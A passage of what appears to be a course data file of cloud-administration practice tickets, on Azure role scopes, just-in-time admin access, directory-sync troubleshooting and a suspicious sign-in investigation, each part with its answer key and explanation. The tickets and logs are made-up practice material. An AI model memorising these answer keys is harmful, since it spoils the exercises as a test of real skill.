          { id: "mg", label: "Management group" },
          { id: "sub", label: "Subscription" },
        ],
        answer: ["mg", "sub", "rg", "res"],
        explanation:
          "Lesson 3: permissions inherit downward, so an assignment high up applies to everything below it.",
      },
      {
        id: "scope-choice",
        kind: "table",
        lesson: 3,
        prompt: "Choose the narrowest scope that works for each new assignment.",
        columns: ["Scope"],
        rows: [
          { id: "ana", label: "Ana's group deploying the finance app", cells: [{ id: "ana-s", column: "Scope" }] },
          { id: "net", label: "A contractor's group building the production network", cells: [{ id: "net-s", column: "Scope" }] },
          { id: "aud", label: "The auditors reading everything (already in place)", cells: [{ id: "aud-s", column: "Scope" }] },
        ],
        options: [
          { id: "rgfin", label: "rg-finance resource group" },
          { id: "subs", label: "Subscription" },
          { id: "rgnet", label: "rg-network-prod resource group" },
          { id: "one", label: "A single virtual machine" },
        ],
        answer: { "ana-s": "rgfin", "net-s": "rgnet", "aud-s": "subs" },
        explanation:
          "Lesson 3: Ana only works with the finance resources, so rg-finance is enough, and a network contractor needs only rg-network-prod. Auditors who must read everything are the case for a subscription-wide Reader.",
      },
      {
        id: "inheritance",
        kind: "single",
        lesson: 3,
        prompt: "You delete Ana's Contributor assignment on rg-finance, but she can still change resources there. What is the likely cause?",
        options: [
          { id: "a", label: "An assignment at a higher scope, such as her Owner on the subscription, still grants access" },
          { id: "b", label: "The change has not been saved in the Activity log" },
          { id: "c", label: "Inheritance can be switched off for one person" },
          { id: "d", label: "Reader roles include write permissions" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: effective access is the union of every assignment at the scope and above, and inheritance cannot be turned off.",
      },
      {
        id: "groups-not-people",
        kind: "single",
        lesson: 1,
        prompt: "Why assign the new roles to SG-Finance-Deployers and SG-Helpdesk rather than to Ana and Ben?",
        options: [
          { id: "a", label: "Access follows group membership as people join and leave, so assignments stay manageable" },
          { id: "b", label: "Roles cannot be given to users at all" },
          { id: "c", label: "Groups bypass the limit on scopes" },
          { id: "d", label: "Groups make the assignment take effect instantly" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: prefer groups. Lesson 3 adds that fewer assignments also keeps you under the subscription limit.",
      },
      {
        id: "assign-command",
        kind: "single",
        lesson: 4,
        prompt: "Which command gives the help desk group the Virtual Machine Contributor role on rg-finance?",
        options: [
          { id: "a", label: "az role assignment create --assignee-object-id <group-object-id> --assignee-principal-type Group --role \"Virtual Machine Contributor\" --scope /subscriptions/<subscription-id>/resourceGroups/rg-finance" },
          { id: "b", label: "az role assignment delete --role \"Virtual Machine Contributor\"" },
          { id: "c", label: "az role definition create --role-definition vm.json" },
          { id: "d", label: "az ad group member add --group SG-Helpdesk --member-id <id>" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: assignment create takes a principal, a role and a scope. Using the group's object ID avoids confusion between groups with similar names.",
      },
      {
        id: "change-order",
        kind: "order",
        lesson: 4,
        prompt: "Put the clean-up steps in the safest order.",
        items: [
          { id: "remove", label: "Remove the three Owner assignments on the subscription" },
          { id: "add", label: "Create the new group assignments at rg-finance" },
          { id: "test", label: "Wait a few minutes and check each person can still do their job" },
          { id: "list", label: "List the current Owners and note them in the ticket" },
        ],
        answer: ["list", "add", "test", "remove"],
        explanation:
          "Lesson 4: add the narrower access first so nobody is locked out, allow time for changes to take effect, then remove the broad role.",
      },
      {
        id: "who-can-assign",
        kind: "multi",
        lesson: 4,
        prompt: "Which roles let you write role assignments at a scope?",
        options: [
          { id: "owner", label: "Owner" },
          { id: "uaa", label: "User Access Administrator" },
          { id: "rbacadmin", label: "Role Based Access Control Administrator" },
          { id: "contrib", label: "Contributor" },
          { id: "reader", label: "Reader" },
        ],
        answer: ["owner", "uaa", "rbacadmin"],
        explanation:
          "Lesson 4: Contributor manages resources but cannot assign roles. You must hold one of the access-managing roles at that scope or above.",
      },
      {
        id: "custom-role",
        kind: "single",
        lesson: 5,
        prompt: "Ben's team later needs to start, restart and deallocate virtual machines but not resize them, and no built-in role fits. What should you do?",
        options: [
          { id: "a", label: "Check the built-in roles first, then define a custom role listing only those actions, assignable at the subscription" },
          { id: "b", label: "Give Ben Contributor so it always works" },
          { id: "c", label: "Use NotActions to deny resizing while keeping Owner" },
          { id: "d", label: "Create a deny assignment in the portal" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: create a custom role only when no built-in role fits. NotActions is not a deny, and normal users cannot create deny assignments.",
      },
      {
        id: "locks",
        kind: "single",
        lesson: 5,
        prompt: "Chen has Reader but a colleague says a resource could not be deleted even by an Owner. What explains this?",
        options: [
          { id: "a", label: "A CanNotDelete resource lock, which applies whatever someone's role says" },
          { id: "b", label: "Owner cannot delete anything" },
          { id: "c", label: "Reader overrides Owner" },
          { id: "d", label: "Role changes always block deletion" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: locks and deny assignments are separate controls that can block someone whose role looks correct.",
      },
      {
        id: "record",
        kind: "multi",
        lesson: 5,
        prompt: "Which lines belong in the before-and-after record Marcus asked for?",
        options: [
          { id: "before", label: "Before: Ana, Ben and Chen each Owner on the subscription" },
          { id: "after", label: "After: Contributor, Virtual Machine Contributor and Cost Management Reader to groups at their narrowest scopes" },
          { id: "reason", label: "The ticket reference and why each person needs that access" },
          { id: "removed", label: "The three Owner assignments removed, with the date" },
          { id: "pw", label: "Each person's password" },
        ],
        answer: ["before", "after", "reason", "removed"],
        explanation:
          "Lessons 4 and 5: keep the principal, role, scope and reason for each change. Passwords never belong in a record.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "privileged-access-and-just-in-time-access",
    slug: "replace-standing-admin-rights",
    ticket: {
      id: "CHG-3015",
      title: "Replace Standing Admin Rights",
      priority: "Normal",
      from: "Marcus Webb, IT Manager",
      request:
        "Our auditors dislike permanent admin accounts. Can people get admin only when they need it? Work out what is wrong today, how each administrator should hold the role instead, which activation rules to set, and how we keep emergency access and clean up old access.",
      requirements: [
        "Use the evidence on this page: Marcus's note, the current Global Administrator assignments, the proposed activation rules and the emergency access accounts.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: Auditor finding on admin accounts\n\nHi,\nThe auditors found that five people hold Global Administrator all the time, and several of them use the same account for email and browsing. They want admin rights only when needed, a record of why, a second person approving the most powerful role, and a regular check that nobody keeps access they no longer need. We have the licences for Privileged Identity Management and access reviews.\nMarcus",
      },
      {
        id: "assignments",
        title: "Global Administrator assignments today",
        kind: "table",
        body:
          "Person | Assignment | Daily use\nMarcus Webb (IT Manager) | Active, permanent | Everyday mailbox and admin work\nAnita Rao (Network lead) | Active, permanent | Mostly resets passwords\nTom Eze (Contractor, contract ended in March) | Active, permanent | Account still enabled\nLeah Kim (Security) | Active, permanent | Admin work only\nSam Ortiz (Helpdesk) | Active, permanent | Resets passwords all day",
      },
      {
        id: "rules",
        title: "Proposed role settings for Global Administrator",
        kind: "table",
        body:
          "Setting | Draft value\nMaximum activation duration | 24 hours\nRequire justification | Off\nRequire MFA on activation | On\nRequire approval | Off\nApprovers | None chosen",
      },
      {
        id: "emergency",
        title: "Emergency access accounts today",
        kind: "table",
        body:
          "Account | Type | Notes\nbg-admin-01@contoso.onmicrosoft.com | Cloud-only, Global Administrator | Phone number of Marcus is the only MFA method; never tested\nSecond emergency account | Does not exist | -",
      },
    ],
    parts: [
      {
        id: "problem",
        kind: "multi",
        lesson: 1,
        prompt: "Looking at the assignments, which are real problems? Choose all that apply.",
        options: [
          { id: "standing", label: "Every holder has standing (always-on) Global Administrator access" },
          { id: "former", label: "A contractor whose contract ended still holds the role" },
          { id: "shared", label: "Marcus uses the same account for email and administration" },
          { id: "leah", label: "Leah uses an account for admin work only" },
          { id: "least", label: "Anita and Sam need only to reset passwords, which a smaller role covers" },
        ],
        answer: ["standing", "former", "shared", "least"],
        explanation:
          "Lesson 1: a privileged account is dangerous when it is stolen, and standing access makes it dangerous at any hour. Leftover access from role creep, a mixed everyday and admin account, and a role wider than the job needs are the problems to fix. A separate admin-only account, like Leah's, is the good practice.",
      },
      {
        id: "assignmenttype",
        kind: "table",
        lesson: 2,
        prompt: "Choose the right assignment for each person once PIM is in place.",
        columns: ["Person", "Assignment"],
        rows: [
          { id: "marcus", label: "Marcus and Leah, who sometimes need Global Administrator", cells: [{ id: "marcus", column: "Assignment" }] },
          { id: "tom", label: "Tom Eze, the contractor whose contract has ended", cells: [{ id: "tom", column: "Assignment" }] },
          { id: "sam", label: "Anita and Sam, who only reset passwords", cells: [{ id: "sam", column: "Assignment" }] },
        ],
        options: [
          { id: "eligible", label: "Eligible Global Administrator" },
          { id: "remove", label: "Remove the assignment" },
          { id: "active", label: "Active, permanent Global Administrator" },
          { id: "smaller", label: "Eligible for a smaller role such as Helpdesk Administrator" },
        ],
        answer: { marcus: "eligible", tom: "remove", sam: "smaller" },
        explanation:
          "Lesson 2: an eligible assignment lets a person request the role and lose it automatically, so nobody holds Global Administrator all day. Remove access that is no longer needed, and give people who only reset passwords a smaller role, which is least privilege. Do this by removing the old permanent assignment too, or the person still holds standing access.",
      },
      {
        id: "rulesetup",
        kind: "table",
        lesson: 3,
        prompt: "Choose the value to set for Global Administrator in each row of the role settings.",
        columns: ["Setting", "Value"],
        rows: [
          { id: "duration", label: "Maximum activation duration", cells: [{ id: "duration", column: "Value" }] },
          { id: "justify", label: "Require justification and ticket information", cells: [{ id: "justify", column: "Value" }] },
          { id: "approval", label: "Require approval to activate", cells: [{ id: "approval", column: "Value" }] },
        ],
        options: [
          { id: "short", label: "A short time, such as 2 hours" },
          { id: "max", label: "The longest allowed, 24 hours" },
          { id: "on", label: "On" },
          { id: "off", label: "Off" },
        ],
        answer: { duration: "short", justify: "on", approval: "on" },
        explanation:
          "Lesson 3: shorter is safer, and the longest duration brings standing access back. Justification and a ticket number let each activation be matched to a request, and approval by a second person is for the highest roles such as Global Administrator, which is exactly what the auditors asked for.",
      },
      {
        id: "approvers",
        kind: "single",
        lesson: 3,
        prompt: "Who should be chosen as approvers for Global Administrator activations?",
        options: [
          { id: "a", label: "Two reachable people who do not need to approve their own requests, such as the security lead and a second manager, so one absence does not block an outage fix." },
          { id: "b", label: "Only Marcus, because he is the IT Manager." },
          { id: "c", label: "Everyone who is eligible for the role, so they approve each other." },
          { id: "d", label: "No approvers, so the request is approved automatically after a delay." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: approvers must be reachable, there should be a backup, and they should not be the people asking. One approver on holiday during an outage defeats the rule, and approvers who are themselves holders of the role being approved weaken it.",
      },
      {
        id: "breakglass",
        kind: "multi",
        lesson: 5,
        prompt: "Looking at the emergency access accounts, which steps are right? Choose all that apply.",
        options: [
          { id: "second", label: "Create a second cloud-only emergency account, so one lost credential does not lock everyone out" },
          { id: "mfa", label: "Give each account a phishing-resistant method, such as a FIDO2 key stored in a sealed place, instead of one person's phone" },
          { id: "alert", label: "Alert on any sign-in by these accounts and test them regularly, recording each test" },
          { id: "pim", label: "Make the emergency accounts eligible in PIM like everyone else" },
          { id: "daily", label: "Use the accounts for routine admin work so they stay tested" },
        ],
        answer: ["second", "mfa", "alert"],
        explanation:
          "Lesson 5: keep at least two cloud-only emergency accounts with a permanent active Global Administrator assignment, protected by a method not tied to one person, monitored and tested. PIM itself depends on sign-in, so these are not eligible, and using them daily removes the warning that any sign-in should give.",
      },
      {
        id: "review",
        kind: "order",
        lesson: 4,
        prompt: "Put the steps of setting up a quarterly review of privileged roles in a sensible order.",
        items: [
          { id: "reviewers", label: "Choose reviewers, such as a security lead, and ask for a reason on each decision" },
          { id: "scope", label: "Choose the scope: the privileged roles to review" },
          { id: "schedule", label: "Set it to recur every 3 months with a duration to respond, and a default for no response" },
          { id: "pilot", label: "Run a first review on one role to check reviewers understand it" },
          { id: "verify", label: "After each review, check that denied users really lost access" },
        ],
        answer: ["scope", "reviewers", "schedule", "pilot", "verify"],
        explanation:
          "Lesson 4: decide what is reviewed and who reviews it, then set the schedule and the default for no response. Pilot on a small scope first, and close the loop by confirming that denied access was actually removed. Auto apply results helps, but you still check.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "hybrid-identity-and-directory-sync",
    slug: "fix-a-user-who-cannot-sign-in",
    ticket: {
      id: "INC-3016",
      title: "Fix a User Who Cannot Sign In to the Cloud",
      priority: "Normal",
      from: "Grace Liu, HR Coordinator",
      request:
        "Chris moved to Finance yesterday but still cannot reach the Finance apps in the cloud. HR has already updated the staff record. Can you find where the change did not arrive, fix it without making Chris a new account, and tell us what happened?",
      requirements: [
        "Use the evidence on this page: Grace's note, the on-premises check, the sync scheduler, the cloud account and the sign-in method.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Grace's note",
        kind: "email",
        body:
          "Subject: Chris cannot open the Finance apps\n\nHi,\nChris Okoye moved from Sales to Finance yesterday. He can sign in to the portal with his usual password, but the Finance apps say he does not have access, and his profile in the cloud still shows Sales. HR changed his job in the staff system. Please do not make him a new account, he has a year of mailbox and files.\nThanks, Grace",
      },
      {
        id: "onprem",
        title: "On-premises check",
        kind: "log",
        body:
          "PS> Get-ADUser chris -Properties Department,MemberOf,DistinguishedName | Select-Object Department,DistinguishedName\n\nDepartment DistinguishedName\n---------- -----------------\nSales      CN=Chris Okoye,OU=Sales,OU=Staff,DC=contoso,DC=com\n\nPS> Get-ADPrincipalGroupMembership chris | Select-Object Name\n\nName\n----\nDomain Users\nSales-Apps\n\nSync scope (Connect Sync): OU=Sales,OU=Staff; OU=Finance,OU=Staff; OU=IT,OU=Staff",
      },
      {
        id: "scheduler",
        title: "Sync server scheduler",
        kind: "log",
        body:
          "PS> Get-ADSyncScheduler\n\nAllowedSyncCycleInterval         : 00:30:00\nCurrentlyEffectiveSyncCycleInterval : 00:30:00\nSyncCycleEnabled                 : True\nMaintenanceEnabled               : True\nStagingModeEnabled               : False\nNextSyncCyclePolicyType          : Delta\nNextSyncCycleStartTimeInUTC      : 09:42:00",
      },
      {
        id: "cloud",
        title: "The cloud account",
        kind: "log",
        body:
          "PS> Get-MgUser -UserId chris@contoso.com -Property DisplayName,Department,OnPremisesSyncEnabled,OnPremisesLastSyncDateTime | Select-Object DisplayName,Department,OnPremisesSyncEnabled,OnPremisesLastSyncDateTime\n\nDisplayName  Department OnPremisesSyncEnabled OnPremisesLastSyncDateTime\n-----------  ---------- --------------------- --------------------------\nChris Okoye  Sales      True                  2026-12-17T09:12:08Z\n\nPS> Get-MgDomain | Select-Object Id,AuthenticationType\n\nId           AuthenticationType\n--           ------------------\ncontoso.com  Managed",
      },
    ],
    parts: [
      {
        id: "source",
        kind: "single",
        lesson: 5,
        prompt: "Working from the source outwards, where did Chris's change fail to arrive?",
        options: [
          { id: "a", label: "It was never made in Active Directory: his on-premises account still says Sales, so there was nothing new to sync." },
          { id: "b", label: "The sync server is switched off, so no change reaches the cloud." },
          { id: "c", label: "The cloud account is cloud-only and has to be edited in the Entra admin center." },
          { id: "d", label: "Chris's account was moved to an OU that is outside the sync scope." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: start at the source. The on-premises account still shows the Sales department and the Sales OU, and the cloud copy matches it. The sync is copying exactly what Active Directory says, so the fix belongs in Active Directory.",
      },
      {
        id: "healthy",
        kind: "multi",
        lesson: 5,
        prompt: "Which facts in the evidence show the sync itself is healthy? Choose all that apply.",
        options: [
          { id: "enabled", label: "The scheduler is enabled and the server is not in staging mode" },
          { id: "recent", label: "The last sync (09:12) and the next cycle (09:42) are 30 minutes apart, so cycles are running on schedule" },
          { id: "synced", label: "The cloud account has OnPremisesSyncEnabled set to True, so it is managed from on-premises" },
          { id: "scope", label: "Chris's current OU, OU=Sales,OU=Staff, is inside the sync scope" },
          { id: "differ", label: "The department in the cloud differs from the one in Active Directory" },
        ],
        answer: ["enabled", "recent", "synced", "scope"],
        explanation:
          "Lessons 1, 2 and 5: an enabled scheduler outside staging mode exports, a recent last-sync time shows cycles are running, OnPremisesSyncEnabled True means the account is synced, and an OU inside the scope means the object is sent. The two departments do not differ: both say Sales, which is why the sync is not the problem.",
      },
      {
        id: "cycle",
        kind: "table",
        lesson: 2,
        prompt: "Choose the right description for each sync behaviour, so you can explain the cycle to Grace.",
        columns: ["Behaviour", "What it is"],
        rows: [
          { id: "delta", label: "Entra Connect Sync default schedule", cells: [{ id: "delta", column: "What it is" }] },
          { id: "cloudsync", label: "Entra Cloud Sync cycle", cells: [{ id: "cloudsync", column: "What it is" }] },
          { id: "full", label: "A full sync", cells: [{ id: "full", column: "What it is" }] },
        ],
        options: [
          { id: "thirty", label: "A delta sync of changes only, every 30 minutes" },
          { id: "two", label: "A short cycle of about two minutes" },
          { id: "all", label: "Re-evaluates every object, used after changing sync rules" },
          { id: "never", label: "Never runs unless a person starts it" },
        ],
        answer: { delta: "thirty", cloudsync: "two", full: "all" },
        explanation:
          "Lesson 2: Connect Sync runs a delta sync every 30 minutes by default, Cloud Sync cycles about every two minutes, and a full sync re-checks the whole directory, which is why it is saved for rule changes and not for one user.",
      },
      {
        id: "signin",
        kind: "single",
        lesson: 3,
        prompt: "Chris can sign in with his password but the Finance apps refuse him. What does the contoso.com domain showing Managed tell you?",
        options: [
          { id: "a", label: "Sign-in is checked by Entra ID or a pass-through agent, not by federation, and it works, so the problem is what he is allowed to open, not how he signs in." },
          { id: "b", label: "Password hash sync has failed and his password needs to be reset." },
          { id: "c", label: "AD FS is down and has to be restarted." },
          { id: "d", label: "Seamless SSO is broken and the AZUREADSSOACC account was deleted." },
        ],
        answer: "a",
        explanation:
          "Lessons 3 and 4: Managed means the cloud validates the password (password hash sync) or hands it to pass-through agents, and Chris's sign-in works. The refusal comes from his access, which depends on his department and the groups that grant the apps, and those are still the Sales ones.",
      },
      {
        id: "actions",
        kind: "multi",
        lesson: 5,
        prompt: "Which actions are right for this ticket? Choose all that apply.",
        options: [
          { id: "ad", label: "Change Chris's department and group membership in Active Directory, in the Finance OU" },
          { id: "delta", label: "Start a delta sync on the active sync server instead of waiting for the 30-minute cycle" },
          { id: "check", label: "Confirm in the cloud that the department and last sync time updated, then that Chris can open the Finance apps" },
          { id: "recreate", label: "Delete Chris's cloud account and create a new one with the right department" },
          { id: "cloudedit", label: "Change his department in the Entra admin center, since that is quicker" },
          { id: "fullsync", label: "Run a full sync in business hours to be sure" },
        ],
        answer: ["ad", "delta", "check"],
        explanation:
          "Lesson 5: fix the source, force a delta sync, and check the result. Deleting and recreating the account gives it a new anchor and loses his mailbox and files, a cloud edit on a synced user is refused or overwritten at the next sync, and a full sync is heavy and not needed for one change.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 5,
        prompt: "Put the fix in a sensible order.",
        items: [
          { id: "confirm", label: "Check Chris's department and last sync time in the cloud, and that he can open a Finance app" },
          { id: "note", label: "Tell Grace and Chris, and write the resolution note with the cause" },
          { id: "delta", label: "Run Start-ADSyncSyncCycle -PolicyType Delta on the sync server" },
          { id: "fix", label: "Set the department to Finance and move him to the Finance OU and the Finance-Apps group in Active Directory" },
        ],
        answer: ["fix", "delta", "confirm", "note"],
        explanation:
          "Lesson 5: correct the source first, then force the sync, then check the result in the cloud, and only then tell the user and close the ticket. Closing before checking that he can open the app is one of the lesson's common mistakes.",
      },
      {
        id: "resolution",
        kind: "single",
        lesson: 5,
        prompt: "Which resolution note is best?",
        options: [
          { id: "a", label: "Cause: Chris's on-premises account was never updated, so the cloud copy still showed Sales. Fix: changed his department, OU and group in Active Directory and ran a delta sync. Confirmed the cloud shows Finance and Chris opened the Finance app at 09:50. Group access can take a few minutes to catch up, so ask him to sign out and in again." },
          { id: "b", label: "Fixed. Please close the ticket." },
          { id: "c", label: "Deleted his account and created a new one. He should have access now." },
          { id: "d", label: "The cloud is slow. Wait a day and try again." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: a good note names the cause, the fix, when it took effect and the confirmation that the user can work, and says how long to wait. It also gives the team the real cause so the next HR move starts in Active Directory.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "identity-governance-and-monitoring",
    slug: "investigate-a-suspicious-sign-in",
    ticket: {
      id: "INC-3017",
      title: "Investigate a Suspicious Sign-In",
      priority: "High",
      from: "Nina Haas, Security Analyst",
      request:
        "We got a risky sign-in alert for the finance director, Dana Reyes. Was that really her? Please work through the logs the way we agreed, decide whether the account is compromised, and tell me the safe actions in the right order. I will file your answers as the incident note.",
      requirements: [
        "Use the evidence on this page: Nina's alert, Dana's sign-in log, her usual pattern, the audit log and Dana's reply.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "alert",
        title: "Nina's alert",
        kind: "email",
        body:
          "Subject: Identity Protection alert, dana@contoso.com\n\nHi,\nIdentity Protection flagged dana@contoso.com as a risky user (medium) with an atypical travel detection this morning (UTC). She is our finance director and signs off payments this week, so please do not lock her out unless we are sure. I have messaged her on her office phone, not by email.\nThanks, Nina",
      },
      {
        id: "signins",
        title: "Dana's sign-ins this morning (UTC)",
        kind: "table",
        body:
          "Time | IP address | Country | Device OS | App | Error code\n08:52 | 198.51.100.10 | United States | Windows | Outlook | 50126\n08:53 | 198.51.100.10 | United States | Windows | Outlook | 0\n09:00 | 198.51.100.10 | United States | Windows | Microsoft Teams | 0\n09:38 | 203.0.113.77 | Brazil | Linux | Azure portal | 50074\n09:40 | 203.0.113.77 | Brazil | Linux | Azure portal | 0",
      },
      {
        id: "baseline",
        title: "Dana's usual pattern over the last 30 days",
        kind: "table",
        body:
          "Measure | Usual value\nCountries | United States only\nIP addresses | 198.51.100.10 (office) and 198.51.100.44 (home)\nDevice | One Windows laptop\nApps | Outlook, Microsoft Teams, SharePoint\nAzure portal sign-ins | None\nFailed sign-ins | About one a month, a mistyped password",
      },
      {
        id: "audit",
        title: "Audit log for Dana's account after 09:40 (UTC)",
        kind: "log",
        body:
          "Time   Activity                                    Initiated by            Detail\n09:44  User registered security info                 dana@contoso.com        Authenticator app on a new device\n09:47  Consent to application                       dana@contoso.com        App \"MailSync Pro\", permission to read mail\n10:05  Add member to group                          it-admin@contoso.com    Dana's colleague added to Finance Reports, ticket HD-2291",
      },
      {
        id: "reply",
        title: "Dana's reply by phone",
        kind: "note",
        body:
          "Dana says she has been in the Chicago office all morning, she has never used a Linux machine, and she did not approve any sign-in prompt. She received no MFA request she recognises.",
      },
    ],
    parts: [
      {
        id: "which-log",
        kind: "table",
        lesson: 1,
        prompt: "Nina asks two kinds of question. Which log answers each one?",
        columns: ["Question", "Log"],
        rows: [
          { id: "who", label: "Which IP address did Dana sign in from at 09:40?", cells: [{ id: "who", column: "Log" }] },
          { id: "changed", label: "Who registered a new authenticator app on her account?", cells: [{ id: "changed", column: "Log" }] },
          { id: "consent", label: "Who consented to the MailSync Pro app?", cells: [{ id: "consent", column: "Log" }] },
        ],
        options: [
          { id: "signin", label: "Sign-in log" },
          { id: "audit", label: "Audit log" },
          { id: "risky", label: "Risky users report" },
        ],
        answer: { who: "signin", changed: "audit", consent: "audit" },
        explanation:
          "Lesson 1: sign-in logs record who signed in, from where and with what result; audit logs record changes to the directory and who made them. You need both to investigate anything.",
      },
      {
        id: "codes",
        kind: "table",
        lesson: 1,
        prompt: "Read the Error code column. What does each value mean?",
        columns: ["Row", "Meaning"],
        rows: [
          { id: "typo", label: "08:52, code 50126", cells: [{ id: "typo", column: "Meaning" }] },
          { id: "ok", label: "09:40, code 0", cells: [{ id: "ok", column: "Meaning" }] },
          { id: "mfa", label: "09:38, code 50074", cells: [{ id: "mfa", column: "Meaning" }] },
        ],
        options: [
          { id: "pw", label: "Wrong username or password" },
          { id: "success", label: "The sign-in succeeded" },
          { id: "mfareq", label: "Multifactor authentication was required (not yet completed)" },
          { id: "ca", label: "Blocked by Conditional Access" },
        ],
        answer: { typo: "pw", ok: "success", mfa: "mfareq" },
        explanation:
          "Lesson 1: error code 0 is success, 50126 is a wrong username or password, and 50074 or 50076 means MFA was required or not completed. Most failed sign-ins are typos, so the 08:52 row on its own is nothing to worry about, and it matches Dana's usual one-a-month mistype. The 09:38 row followed by a success at 09:40 shows MFA was then satisfied.",
      },
      {
        id: "detection",
        kind: "single",
        lesson: 2,
        prompt: "Dana signed in from the Chicago office at 09:00 and from Brazil at 09:40. Which Identity Protection detection is that?",
        options: [
          { id: "a", label: "Atypical travel: two sign-ins too far apart for the time between them" },
          { id: "b", label: "Leaked credentials: her password was found in a breach dump" },
          { id: "c", label: "Anonymous IP address: the sign-in came from Tor" },
          { id: "d", label: "Password spray: many accounts tried with one password" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: atypical travel flags sign-ins from places a person could not reach in the time between them. It is a signal, not proof: travellers and VPN users can trigger it, so you check the device and IP address before deciding.",
      },
      {
        id: "baseline-diff",
        kind: "multi",
        lesson: 5,
        prompt: "Compare the 09:40 sign-in with Dana's usual pattern. Which differences are evidence against it being genuine? Choose all that apply.",
        options: [
          { id: "country", label: "A country she has never signed in from" },
          { id: "device", label: "A Linux device when she only uses one Windows laptop" },
          { id: "app", label: "The Azure portal, which she has never used" },
          { id: "typo", label: "A single wrong-password sign-in at 08:52 from her office IP address" },
          { id: "teams", label: "Microsoft Teams sign-in at 09:00 from her office IP address" },
        ],
        answer: ["country", "device", "app"],
        explanation:
          "Lesson 5: compare to the baseline. A new country alone is weak evidence, but a new country, a new device and an app she never uses together are strong evidence. The mistyped password from her usual office address and the Teams sign-in match her normal pattern.",
      },
      {
        id: "audit-footprints",
        kind: "multi",
        lesson: 5,
        prompt: "Check what happened after the suspicious sign-in. Which audit log entries are part of the incident and need undoing? Choose all that apply.",
        options: [
          { id: "mfa", label: "09:44, new authenticator app registered on a new device" },
          { id: "consent", label: "09:47, consent to the MailSync Pro app" },
          { id: "group", label: "10:05, a colleague added to Finance Reports by IT under ticket HD-2291" },
        ],
        answer: ["mfa", "consent"],
        explanation:
          "Lesson 5: after a suspicious sign-in, look in the audit log for new MFA methods, consent to new apps, role changes and password resets. An attacker-registered authenticator lets them sign back in, and the app consent can keep reading mail. The group change was made by IT for a ticket and is unrelated.",
      },
      {
        id: "decision",
        kind: "single",
        lesson: 2,
        prompt: "Dana was in Chicago, has no Linux machine and approved nothing. What should Nina do with the risky user in Identity Protection?",
        options: [
          { id: "a", label: "Confirm the user as compromised, then contain the account" },
          { id: "b", label: "Dismiss the risk, because only a medium flag was raised" },
          { id: "c", label: "Confirm the sign-in as safe, because the code was 0 (success)" },
          { id: "d", label: "Close it as a false positive without further action, because Dana is a senior user" },
        ],
        answer: "a",
        explanation:
          "Lesson 2 and lesson 5: the evidence is strong (new country, new device, an unusual app, MFA passed on a device Dana does not own, and changes made afterwards, confirmed by Dana). Confirming compromised raises the user to high risk and teaches the system. A successful sign-in only shows the attacker got in, and dismissing a real compromise leaves it open.",
      },
      {
        id: "contain",
        kind: "order",
        lesson: 5,
        prompt: "Put the actions in a sensible order for Dana's account.",
        items: [
          { id: "note", label: "Write the incident note with the evidence, the decision and the actions" },
          { id: "revoke", label: "Revoke her sign-in sessions so existing tokens stop working" },
          { id: "audit", label: "Review the audit trail and remove the MailSync Pro consent" },
          { id: "reset", label: "Require a password reset" },
          { id: "mfa", label: "Remove the unknown authenticator app from her authentication methods" },
          { id: "ask", label: "Ask Dana through a known channel whether she was travelling" },
        ],
        answer: ["ask", "reset", "revoke", "mfa", "audit", "note"],
        explanation:
          "Lesson 5: ask the user first (Nina already phoned, not emailed, the possibly compromised mailbox), then contain: reset the password and revoke sessions, because a reset alone leaves stolen tokens working, then check and remove attacker-added MFA methods and review what the account did. Record everything in the incident note so the next person can see why.",
      },
      {
        id: "governance",
        kind: "single",
        lesson: 4,
        prompt: "Nina also wants contractors who work on Finance Reports to have access that ends on its own and is rechecked. Which design fits?",
        options: [
          { id: "a", label: "An access package with an approval step and an expiry date, plus a recurring access review where no response removes access" },
          { id: "b", label: "Add each contractor to the group permanently and review it once at launch" },
          { id: "c", label: "An access review where no response keeps access, so ignored reviews change nothing" },
          { id: "d", label: "One access package for everything Finance uses, with no expiry" },
        ],
        answer: "a",
        explanation:
          "Lessons 3 and 4: an access package bundles the access, needs an approver and expires automatically, and a recurring access review catches anything that goes stale. Setting no response to keep access, never expiring access, or making packages too wide are the common mistakes the lessons warn about.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "virtual-machine-fundamentals",
    slug: "choose-a-vm-size-for-a-workload",
    ticket: {
      id: "REQ-3018",
      title: "Choose a VM Size for a Workload",
      priority: "Normal",
      from: "Tom Fischer, Project Manager",
      request:
        "We have a web server, a database and a batch job to move into the cloud. What size servers should each one be, and what should I tell finance about running costs? I need the sizing table for tomorrow's planning meeting.",
      requirements: [
        "Use the evidence on this page: Tom's email, the workload measurements and the example size list.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
        "All figures here are made-up examples for practice. Always check the provider's current size pages and pricing calculator before you quote real numbers.",
      ],
    },
    evidence: [
      {
        id: "email",
        title: "Tom's email",
        kind: "email",
        body:
          "Subject: Three servers for the shop\n\nHi,\nHere is what we are moving. 1) The company web shop: a few hundred visitors a day, mostly reading pages, quiet at night. 2) The orders database: it keeps a lot of data in memory so lookups are fast, and it must be on all day. 3) A stock report that runs for about one hour every night and then has nothing to do until the next night. Finance asked whether we can just pick the biggest size so nobody ever complains. What do you suggest?\nThanks, Tom",
      },
      {
        id: "measurements",
        title: "Measurements from the current servers (example figures)",
        kind: "table",
        body:
